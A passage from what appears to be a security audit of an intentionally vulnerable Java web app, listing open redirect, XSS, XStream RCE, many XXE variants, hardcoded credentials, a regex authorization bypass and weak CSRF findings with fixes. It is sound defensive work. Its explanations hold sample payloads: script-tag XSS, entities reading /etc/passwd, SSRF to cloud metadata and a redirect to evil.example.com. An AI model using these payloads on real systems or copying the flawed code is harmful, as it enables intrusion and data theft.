- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `response.sendRedirect()` is called with the raw, user-controlled `url` parameter and no whitelist validation. An attacker crafts `GET /urlRedirect/sendRedirect?url=https://evil.example.com` and the server responds with a 302 to that external URL. This allows phishing/redirection attacks that abuse the application's trusted domain (the contrast endpoint `/urlRedirect/sendRedirect/sec` shows the intended mitigation via `SecurityUtil.checkURL`, which this endpoint omits).

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unencoded request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned directly in the HTTP response body without any HTML encoding. Since the method returns `String` with `@ResponseBody` and no `Content-Type` restriction preventing HTML rendering, an attacker can craft a URL such as `/xss/reflect?xss=<script>alert(1)</script>` (or use `<img src=x onerror=...>` to bypass CSP-less pages) and have a victim click it. The injected script executes in the context of the application origin, enabling cookie theft, session hijacking, or defacement. The safe `encode()` helper exists in the same class but is not applied here.

### [HIGH] Stored XSS via attacker-controlled cookie value reflected back
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-45`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
- **Explanation**: The raw `xss` parameter is stored into a cookie without validation or encoding. An attacker can set the victim's `xss` cookie to a payload such as `<script>alert(document.cookie)</script>` (e.g., via a crafted link to `/xss/stored/store?xss=<script>...`, or by setting the cookie for the domain through a subdomain/subcookie injection). The payload persists in the browser and is later rendered.

### [HIGH] Stored XSS payload rendered without output encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:57-58`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `xss` cookie value is returned verbatim in the response body with no HTML encoding. Combined with the `/xss/stored/store` endpoint, this forms a stored XSS: the attacker plants `<script>alert(1)</script>` in the victim's cookie, and every subsequent visit of the victim to `/xss/stored/show` executes attacker-controlled JavaScript in the trusted origin. Impact includes session/cookie theft and persistent client-side compromise. Applying the existing `encode()` helper (as done in `/xss/safe`) would remediate this.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes an attacker-controlled XML request body with XStream configured with `AnyTypePermission.ANY`, which disables all type filtering and allows arbitrary classes to be instantiated during deserialization. An attacker sends a POST to `/xstream` with `Content-Type: application/xml` containing a gadget-chain payload (e.g., `ProcessBuilder` / `EventHandler` / imageio gadget chains depending on the classpath), causing arbitrary command execution on the server. Because `AnyTypePermission.ANY` is explicitly granted, this is exploitable regardless of XStream version — the comment claiming the fix is "update xstream to 1.4.11" is incorrect, since the blanket permission re-enables the vulnerability even in patched versions. Impact is full server compromise (RCE). The correct fix is to remove `AnyTypePermission.ANY` and use a whitelist via `XStream.addPermission(NoTypePermission.NONE)` plus explicit `allowTypes` for the expected DTOs.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader parsing of user-controlled request body
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The raw POST body is parsed by a default-configured `XMLReader` with external entities and DTDs enabled. An attacker can submit an XML document containing an external entity (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL) to read local files or perform SSRF from the server. The result is not echoed back, but out-of-band exfiltration via parameter entities works.

### [HIGH] XXE in SAXBuilder (JDOM2) parsing of user-controlled request body
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated with default settings, which allow DTD processing and external entity resolution. A crafted XML payload in the request body enables local file disclosure and SSRF (blind, exfiltratable out-of-band).

### [HIGH] XXE in SAXReader (dom4j) parsing of user-controlled request body
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: `SAXReader` with default configuration resolves external entities. An attacker-supplied XML with a malicious DTD can read arbitrary local files or trigger internal network requests (SSRF). No hardening features are set on this endpoint.

### [HIGH] XXE in SAXParser parsing of user-controlled request body
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` defaults do not disable DTDs or external entities. Attacker-controlled XML in the POST body can reference `file://` or `http://` entities, leading to local file read and SSRF (blind XXE).

### [HIGH] XXE in Apache Commons Digester parsing of user-controlled request body
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` wraps an unhardened SAX parser. External entities in the attacker-supplied XML are resolved, enabling file disclosure and SSRF via out-of-band channels.

### [HIGH] XXE in DocumentBuilder with response reflection (direct file read)
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: The unhardened `DocumentBuilder` resolves external entities, and the parsed node text content is returned directly in the HTTP response. An attacker sends `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>` and reads the file contents directly in the response — no out-of-band channel needed. This also enables SSRF against internal services with the response reflected back.

### [HIGH] XXE via XInclude in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude support is explicitly enabled on an unhardened parser. An attacker can use `<xi:include href="file:///etc/passwd" parse="text"/>` in the request body to include local file contents into the parsed document (and, via the `response()` helper, into server logs), or reference internal URLs for SSRF.

### [HIGH] XXE in XMLReader obtained from SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` retrieved from the default `SAXParser` has external entity resolution enabled. Attacker-controlled XML allows local file read and SSRF (blind XXE with OOB exfiltration).

### [HIGH] XXE in dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses a default `SAXReader` that processes DTDs and external entities. Unless dom4j is ≥ 2.1.1 (where ENTITY handling is disabled), an attacker can supply XML with external entities to read local files or perform SSRF. The code comment itself acknowledges the fix depends on the library version, so this is exploitable with vulnerable dom4j versions.

### [HIGH] XXE in Spring Data ProjectedPayload XML binding (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-437`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    ...
    return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
}
...
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: XMLBeam `@ProjectedPayload` binding of untrusted request bodies is vulnerable to XXE (CVE-2018-1259) in affected org.xmlbeam versions: the underlying parser resolves external entities, and the extracted value is reflected in the response, allowing direct local file read (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` placed in `//userName`) and SSRF against internal services.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection via uploaded XLSX file
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: An XLSX file is an OOXML package (a ZIP containing XML parts such as `[Content_Types].xml`). `XSSFWorkbook` parses these XML parts with an XML parser that, in poi-ooxml versions ≤ 3.14 (XXE in ≤ 3.10, DoS in ≤ 3.14 per the file's own documentation), does not disable external entity resolution. An attacker uploads a crafted `.xlsx` whose embedded XML contains a malicious DTD, e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` external entity. The parser resolves the entity while processing the workbook, allowing the attacker to:
  - read arbitrary local files on the server (exfiltrated via error messages, cell content, or out-of-band channels),
  - perform SSRF against internal services (`http://169.254.169.254/...`, internal admin endpoints),
  - cause denial of service via entity-expansion ("billion laughs") bombs in versions ≤ 3.14.

  The endpoint is unauthenticated and attacker-controlled input flows directly into the vulnerable parser with no entity resolution hardening (no `XMLHelper`/secure processing, no `setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`). Fix by upgrading poi-ooxml to ≥ 3.15 or explicitly hardening the underlying SAX parser used by POI.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection in xlsx-streamer parsing of user-supplied XLSX
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint parses an attacker-controlled XLSX upload directly with `com.monitorjbl.xlsx.StreamingReader`. An XLSX file is a ZIP archive containing XML parts (e.g., `xl/workbook.xml`). Versions of xlsx-streamer below 2.1.0 do not disable external entities / DTDs when parsing these embedded XML documents, so an attacker can craft an XLSX whose `xl/workbook.xml` contains a malicious DTD such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and reference the entity in a cell value. The parser resolves the external entity, allowing the attacker to read arbitrary local files (potentially exfiltrated via error messages or out-of-band channels), perform SSRF against internal services via `http://` entities, and in some configurations cause denial of service via billion-laughs entity expansion. The code comments in the file itself confirm this is the known xlsx-streamer XXE vulnerability, fixed in version 2.1.0+ (or by disabling DTDs/external entities on the underlying XML parser).

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials for in-memory users
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798
- **Evidence**:
```
          .inMemoryAuthentication()
          .withUser("joychou").password("joychou123").roles("USER").and()
          .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The `admin` and `joychou` account passwords are hardcoded in source as plaintext and are not hashed with any `PasswordEncoder`. Anyone with access to the source code or the compiled artifact (JAR decompilation) obtains valid `ADMIN` credentials, giving full privileged access to the application. Passwords should be stored as bcrypt/argon2 hashes and injected from a secrets store, never committed to source.

### [HIGH] Authorization check bypass via case-sensitive regex matcher (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```
          // CVE-2022-22978漏洞代码
          .regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: `RegexRequestMatcher` compiles the pattern without `CASE_INSENSITIVE`, so only the exact lowercase path `/black_path...` is denied. On servlet containers/deployments where request path resolution is case-insensitive (or behind proxies that normalize case), an attacker can request `/BLACK_PATH...` or `/Black_Path...`, which fails the security-constraint regex but still reaches the protected handler — completely bypassing the `denyAll()` access rule on the "black path" resource. This is the exact pattern of CVE-2022-22978 (fixed in Spring Security 5.6.7/5.7.4); the code should be upgraded or `AntPathRequestMatcher`/case-insensitive matching used.

### [MEDIUM] CSRF protection disabled by default and only enforced per HTTP method
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32` and `53-56`
- **CWE**: CWE-352
- **Evidence**:
```
      @Value("${joychou.security.csrf.enabled}")
      private Boolean csrfEnabled = false;
...
              if (!csrfEnabled) {
                  return false;
              }
              return allowedMethods.contains(request.getMethod());
```
- **Explanation**: The custom `csrfRequestMatcher` returns `false` (no CSRF validation) whenever `csrfEnabled` is false, and the field defaults to `false` if the property is absent from configuration. Additionally, even when enabled, only the methods listed in `csrfMethod` (default `POST`) are validated, so state-changing requests using other verbs (e.g., `PUT`, `DELETE`, `PATCH`) are never CSRF-protected. An attacker can host a page that submits cross-site requests against authenticated users' sessions, performing unauthorized state-changing actions (CWE-352). The default should be fail-safe (CSRF enabled) and all non-safe methods should be matched.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
